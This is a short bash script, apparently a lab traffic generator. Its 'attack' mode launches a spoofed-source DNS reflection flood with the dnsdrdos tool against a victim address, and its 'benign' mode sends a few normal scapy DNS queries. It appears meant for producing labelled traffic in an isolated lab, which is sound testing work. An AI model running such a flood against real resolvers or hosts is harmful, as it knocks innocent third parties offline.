#!/bin/bash
# Lab-only DNS reflection generator. attack: dnsdrdos spoofs victim src, floods the resolver -> responses
# reflected at the victim. benign: a few ordinary DNS lookups from a real client.
set -u
MODE="${1:?}"
sleep 3
echo "192.0.2.2" > /tmp/servers.txt
case "$MODE" in
  attack) timeout 12 /opt/tools/dnsdrdos -f /tmp/servers.txt -s 192.0.2.4 -d google.com -l 400 || true ;;  # spoofed-source DNS query flood
  benign) for i in $(seq 1 6); do python3 -c "from scapy.all import *; r=sr1(IP(dst='192.0.2.2')/UDP(sport=RandShort(),dport=53)/DNS(rd=1,qd=DNSQR(qname='example$i.test')),timeout=3,verbose=0)"; sleep 1; done ;;
  *) echo "unknown $MODE" >&2; exit 2 ;;
esac
echo "dns_driver $MODE done"; exit 0
